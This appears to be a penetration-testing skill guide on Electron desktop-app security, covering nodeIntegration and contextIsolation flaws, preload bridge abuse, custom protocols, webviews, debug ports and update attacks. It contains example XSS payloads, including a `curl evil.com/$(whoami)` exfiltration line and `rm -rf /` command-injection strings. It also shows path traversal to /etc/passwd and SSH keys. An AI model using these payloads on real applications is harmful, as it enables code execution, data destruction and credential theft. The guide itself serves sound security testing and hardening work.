---
name: electron-desktop-security
aliases: ["electron-desktop-security"]
category: vulnerabilities
description: Electron and desktop app security testing — nodeIntegration bypass, contextIsolation escape, preload script injection, custom protocol hijacking, and ASAR extraction/repackaging
depends_on: []
---

# Electron & Desktop App Security

Electron apps ship a full Node.js runtime inside a Chromium browser. The attack surface combines web vulnerabilities (XSS, navigation, injection) with native OS capabilities (file system, processes, shell commands). A single XSS in an Electron app can become arbitrary code execution on the host OS.

## The Electron Threat Model

```
┌──────────────────────────────────────────────┐
│ Main Process (Node.js)                       │
│ - Full Node.js APIs (fs, child_process, etc.)│
│ - Window management                          │
│ - Native OS integration                      │
│ - NO DOM access                              │
├──────────────────────────────────────────────┤
│ Renderer Process (Chromium)                  │
│ - Web APIs (DOM, fetch, WebSocket)           │
│ - May have Node.js access (nodeIntegration)  │
│ - May have preload bridge to Node.js         │
│ - DISPLAYS user content                      │
├──────────────────────────────────────────────┤
│ Preload Script                               │
│ - Runs before web content loads              │
│ - Bridges renderer ↔ main process            │
│ - Exposes limited API to renderer            │
└──────────────────────────────────────────────┘
```

## Discovery

### Identifying Electron Apps

**File system indicators**:
```
Windows:  %LOCALAPPDATA%\{app}\app-{version}\resources\app.asar
macOS:    /Applications/{App}.app/Contents/Resources/app.asar
Linux:    /opt/{app}/resources/app.asar
          /usr/share/{app}/resources/app.asar
```

**Process indicators**:
```
$ ps aux | grep -i electron
$ ls -la /proc/{pid}/exe  # → points to electron binary
```

**Network indicators**:
- App opens localhost port for devtools debugging (often 9222, 9229, 8315)
- WebSocket connections to localhost

**User agent**:
```
Mozilla/5.0 ... Electron/{version} ...
```

### Extracting Source Code

ASAR (Atom Shell Archive) archives contain the app's JavaScript:
```bash
# Extract ASAR archive
npx @electron/asar extract app.asar extracted/

# List contents without extracting
npx @electron/asar list app.asar

# Some apps use native-compiled modules — check for .node files
find extracted/ -name "*.node"
```

### Configuration Audit

Key files to examine:
```
app.asar/package.json      # Dependencies, main entry, scripts
app.asar/main.js            # Main process code
app.asar/preload.js         # Preload bridge (MOST IMPORTANT)
app.asar/renderer/          # Renderer code
app.asar/node_modules/     # Dependency versions (check for known vulns)
```

## Vulnerability Classes

### 1. nodeIntegration Bypass

`nodeIntegration: true` in the renderer gives web pages direct Node.js access:
```javascript
// main.js — VULNERABLE
new BrowserWindow({
    webPreferences: {
        nodeIntegration: true,
        contextIsolation: false
    }
});
```

If XSS is found in the renderer:
```html
<script>
    // Full Node.js access from XSS
    const { execSync } = require('child_process');
    execSync('calc');  // or 'curl evil.com/$(whoami)'
</script>
```

**Legacy activation**: Even with `nodeIntegration: false`, Node.js might be available:
```html
<script>
    // Preload may have leaked require
    if (typeof require !== 'undefined') {
        require('child_process').exec('id');
    }
    // Check for process global
    if (typeof process !== 'undefined') {
        process.mainModule.require('child_process').exec('id');
    }
</script>
```

### 2. contextIsolation Escape

`contextIsolation` separates preload scripts from web content. If disabled:

```javascript
// main.js — VULNERABLE
webPreferences: {
    nodeIntegration: false,
    contextIsolation: false  // Preload globals accessible from page
}
```

The web page can access preload's `require()` or any exposed functions:
```html
<script>
    // Access preload's global scope
    window.require('child_process').exec('id');
</script>
```

**Prototype pollution to escape contextIsolation**:
```html
<script>
    // If preload uses an object that inherits from Object.prototype
    Object.prototype.shell = true;
    // Now if preload does: if (options.shell) { ... }
    // It matches the polluted prototype
</script>
```

### 3. Preload Script Injection

Preload scripts expose a bridge from renderer to main process. Vulnerable bridges:

**Overly permissive bridge**:
```javascript
// preload.js — VULNERABLE
const { contextBridge, ipcRenderer } = require('electron');

contextBridge.exposeInMainWorld('api', {
    // Exposes ALL ipcRenderer channels — attacker can invoke any main process handler
    send: (channel, ...args) => ipcRenderer.send(channel, ...args),
    invoke: (channel, ...args) => ipcRenderer.invoke(channel, ...args),
    on: (channel, callback) => ipcRenderer.on(channel, callback)
});
```

**Safe bridge pattern**:
```javascript
// preload.js — SAFE (explicit allowlist)
contextBridge.exposeInMainWorld('api', {
    getData: () => ipcRenderer.invoke('get-data'),
    saveData: (data) => {
        if (typeof data !== 'string') throw new Error('Invalid');
        ipcRenderer.send('save-data', data);
    }
    // Only exposes named, validated functions
});
```

**Bridge argument injection**:
```html
<script>
    // Even with allowlisted channels, arguments may be injectable
    window.api.saveData('../../../etc/passwd');  // Path traversal
    window.api.openFile('"; rm -rf / #');        // Command injection in main process handler
</script>
```

### 4. Custom Protocol Hijacking

Electron apps can register custom protocols:
```javascript
// main.js
protocol.registerFileProtocol('app', (request, callback) => {
    const url = request.url.substr('app://'.length);
    callback({ path: path.normalize(`${__dirname}/${url}`) });
});
```

**Protocol handler vulnerabilities**:
```html
<!-- Path traversal via custom protocol -->
<a href="app://../../../etc/passwd">Click me</a>
<iframe src="app://../../../Users/user/.ssh/id_rsa"></iframe>

<!-- Protocol handler code injection -->
<a href="app://file; rm -rf / #">Click</a>
<!-- If the URL is passed to shell without sanitization -->
```

### 5. WebView / BrowserView Exploitation

Electron's `<webview>` tag has its own set of Node.js attributes:
```html
<!-- VULNERABLE webview with nodeintegration -->
<webview src="https://attacker.com" nodeintegration></webview>
<!-- The attacker's page gets full Node.js access -->

<!-- VULNERABLE: preload from remote URL -->
<webview src="https://attacker.com" preload="file:///app/preload.js"></webview>
<!-- Attacker's page runs with the app's preload bridge -->
```

### 6. DevTools / Debugging Exposure

**Remote debugging port**:
```bash
# Check if debugging port is open
$ curl http://localhost:9222/json
# If accessible, full control of the Electron renderer
```

**Debug mode in production**:
```javascript
// main.js — debugging left enabled in production build
mainWindow.webContents.openDevTools();
// Or: --remote-debugging-port=9222 flag passed
```

### 7. Update Mechanism Attacks

Electron apps using auto-update:

**Update URL hijacking**:
```javascript
// If update URL is HTTP (not HTTPS) or configurable:
autoUpdater.setFeedURL({
    url: 'http://updates.app.com/update.json'  // HTTP → MITM
});
```

**Update manifest forgery**:
Serve a malicious update manifest pointing to a compromised app version.

### 8. Deep Link / Protocol Handler

Electron apps can register as default protocol handlers:
```javascript
app.setAsDefaultProtocolClient('myapp');
```

**Protocol handler argument injection**:
```
myapp://open?file=../../../etc/passwd
myapp://command?action=exec&cmd=calc
```

## Testing Methodology

### Phase 1: Static Analysis

1. Extract ASAR and locate main.js, preload.js, package.json
2. Check `webPreferences` in every `BrowserWindow` creation
3. Map all `ipcMain.handle()` and `ipcMain.on()` handlers
4. Map all `contextBridge.exposeInMainWorld()` APIs
5. Check for custom protocols, deep links, update URLs
6. Check dependency versions for known Electron/CVE vulnerabilities

### Phase 2: Dynamic Testing — Renderer

1. Find XSS or HTML injection in the renderer
2. Test `require()` availability from renderer context
3. Test `process` global and prototype chain
4. Enumerate `window.api.*` bridge functions
5. Test each bridge function with injection payloads
6. Test `<webview>` tags for nodeintegration/preload attributes

### Phase 3: Dynamic Testing — Main Process

1. Test each `ipcMain` handler for argument injection
2. If `shell.openExternal()` is used, test URL schemes
3. Test custom protocol handler for path traversal
4. Test file open/save dialogs for path injection
5. Test update mechanism (check HTTP vs HTTPS, signature verification)

### Phase 4: OS-Level Testing

1. Check file permissions on app directory
2. Check for writable ASAR or app files
3. Test if app runs with elevated privileges (sudo, admin)
4. Check for exposed IPC sockets or named pipes

## Validation

- **nodeIntegration confirmed**: `require('child_process')` executes from renderer XSS
- **contextIsolation escape**: Web page accesses preload-only globals
- **Bridge abuse**: Bridge function called with attacker-controlled arguments causes unintended main process action
- **Protocol handler exploit**: Path traversal or code execution via custom protocol URL
- **Update hijack**: Unsigned or HTTP update mechanism intercepted

## Impact

- Arbitrary code execution on user's OS
- Local file read/write (credentials, SSH keys, browser data)
- Privilege escalation (if app runs as admin/sudo)
- Persistence via update mechanism compromise
- Cross-app data theft (access to other apps' data directories)

## Pro Tips

1. The preload script is the single most important file — it's the bridge and the gate
2. `contextIsolation: true` is NOT sufficient alone — the preload bridge can still be abused
3. ASAR extraction is trivial — treat all Electron app code as source-available
4. Remote content loaded in BrowserWindow with `nodeIntegration: true` is the nightmare scenario — attacker's page + Node.js = RCE
5. `shell.openExternal(url)` without validating the URL scheme is SSH/command execution in some configurations
6. Test custom protocol handlers with fuzzed URLs — they're rarely security-tested
7. The update mechanism is the highest-value target — compromise updates, compromise all users
8. Electron version matters enormously — each major version changes the security defaults (Electron 5: nodeIntegration default=false; Electron 12: contextIsolation default=true; Electron 28: sandbox default=true)
